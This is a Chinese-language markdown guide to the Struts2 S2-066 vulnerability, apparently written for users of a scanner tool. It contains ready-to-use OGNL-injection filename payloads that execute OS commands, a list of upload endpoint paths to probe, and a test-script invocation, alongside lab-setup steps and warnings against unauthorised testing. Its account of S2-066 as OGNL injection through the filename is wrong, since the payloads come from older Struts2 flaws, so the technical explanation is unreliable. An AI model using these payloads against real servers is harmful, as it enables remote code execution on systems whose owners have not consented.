# Struts2 S2-066 (CVE-2023-50164) 漏洞说明

## ⚠️ 重要说明

**https://51cg1.com/archives/25222/ 不是漏洞目标！**

这是一篇关于S2-066漏洞的技术文章，不是实际存在漏洞的网站。

---

## 🎯 S2-066 漏洞原理

### 漏洞描述

Struts2 S2-066是一个文件上传漏洞，影响版本：
- Struts 2.0.0 - 2.3.37
- Struts 2.5.0 - 2.5.32
- Struts 6.0.0 - 6.3.0

### 触发条件

1. **必须有文件上传功能** - 目标必须是Struts2的文件上传端点
2. **特定的URL路径** - 通常是 `/upload.action` 或 `/fileUpload.action`
3. **未修复的版本** - Struts2版本在受影响范围内

### 攻击方式

通过构造特殊的文件名来注入OGNL表达式：

```
文件名: %{(#cmd='whoami').(#p=new java.lang.ProcessBuilder(#cmd))...}.txt
```

当Struts2处理这个文件名时，会将其当作OGNL表达式执行。

---

## 🔍 为什么测试失败？

### 1. URL不正确

```
❌ 错误: https://51cg1.com/archives/25222/
✅ 正确: http://vulnerable-target.com/upload.action
```

### 2. 目标不是Struts2应用

```
51cg1.com 是一个博客网站，不是Struts2应用
需要找到真正使用Struts2的目标
```

### 3. 没有文件上传功能

```
S2-066需要文件上传端点
如果目标没有上传功能，漏洞无法触发
```

---

## 🎯 如何正确测试S2-066？

### 步骤1：找到Struts2应用

识别特征：
- URL包含 `.action` 或 `.do`
- 响应头包含 `Struts`
- 错误页面显示Struts信息

### 步骤2：找到文件上传端点

常见路径：
```
/upload.action
/fileUpload.action
/uploadFile.action
/doUpload.action
/admin/upload.action
```

### 步骤3：测试漏洞

```bash
python test_s2_066.py http://target.com/upload.action whoami
```

---

## 📝 测试目标推荐

### 合法测试环境

1. **本地搭建**
   ```bash
   # 使用Docker搭建漏洞环境
   docker pull vulfocus/struts2-066
   docker run -d -p 8080:8080 vulfocus/struts2-066
   
   # 测试
   python test_s2_066.py http://localhost:8080/upload.action whoami
   ```

2. **Vulhub**
   ```bash
   git clone https://github.com/vulhub/vulhub.git
   cd vulhub/struts2/s2-066
   docker-compose up -d
   
   # 测试
   python test_s2_066.py http://localhost:8080/upload.action whoami
   ```

3. **在线靶场**
   - HackTheBox
   - TryHackMe
   - PentesterLab

### ⚠️ 警告

**不要对未授权的目标进行测试！**

- ❌ 不要测试真实的生产环境
- ❌ 不要测试未经授权的网站
- ✅ 只在自己搭建的环境中测试
- ✅ 只在有授权的渗透测试中使用

---

## 🛠️ 正确的Payload

### Payload 1: 标准OGNL注入

```
%{(#request.map=#@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).
(#cmd='whoami').
(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win'))).
(#cmds=(#iswin?{'cmd.exe','/c',#cmd}:{'/bin/bash','-c',#cmd})).
(#p=new java.lang.ProcessBuilder(#cmds)).
(#p.redirectErrorStream(true)).
(#process=#p.start()).
(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream())).
(@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros)).
(#ros.flush())}.txt
```

### Payload 2: 简化版本

```
%{(#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).
(#w=#context.get('com.opensymphony.xwork2.dispatcher.HttpServletResponse').getWriter()).
(#w.print(@org.apache.commons.io.IOUtils@toString(@java.lang.Runtime@getRuntime().exec('whoami').getInputStream()))).
(#w.close())}.txt
```

### Payload 3: 带路径遍历

```
../%{OGNL_EXPRESSION}.txt
```

---

## 🔧 使用我们的工具测试

### 1. 扫描Struts2应用

```bash
# 启动扫描器
python backend/main.py

# 访问 http://localhost:8000
# 输入目标URL（必须是Struts2应用）
```

### 2. 查看CVE检测结果

扫描器会自动检测：
- 是否是Struts2应用
- Struts2版本
- 是否存在S2-066漏洞

### 3. 智能验证

点击漏洞详情中的"智能验证"按钮：
- 第1层：规则引擎（快速测试）
- 第2层：自适应探测（多种payload）
- 第3层：AI辅助（智能生成）

---

## 📊 S2-066 vs 其他Struts2漏洞

| 漏洞 | CVE | 触发方式 | 难度 |
|------|-----|---------|------|
| S2-045 | CVE-2017-5638 | Content-Type头 | 简单 |
| S2-046 | CVE-2017-5638 | Content-Disposition | 简单 |
| S2-057 | CVE-2018-11776 | namespace参数 | 中等 |
| **S2-066** | **CVE-2023-50164** | **文件上传文件名** | **中等** |

---

## 💡 总结

### 为什么你的测试失败了？

1. **URL错误** - 51cg1.com是文章网站，不是漏洞目标
2. **没有上传功能** - S2-066需要文件上传端点
3. **不是Struts2** - 目标不是Struts2应用

### 如何正确测试？

1. **搭建本地环境** - 使用Docker搭建漏洞环境
2. **找到正确的URL** - 必须是 `/upload.action` 等上传端点
3. **使用正确的payload** - 文件名包含OGNL表达式

### 下一步

1. 使用Docker搭建S2-066漏洞环境
2. 使用我们的测试脚本验证
3. 在扫描器中测试智能验证功能

---

## 🔗 参考资料

- [Apache Struts2 S2-066官方公告](https://cwiki.apache.org/confluence/display/WW/S2-066)
- [CVE-2023-50164详情](https://nvd.nist.gov/vuln/detail/CVE-2023-50164)
- [51cg1.com技术文章](https://51cg1.com/archives/25222/)
- [Vulhub漏洞环境](https://github.com/vulhub/vulhub)
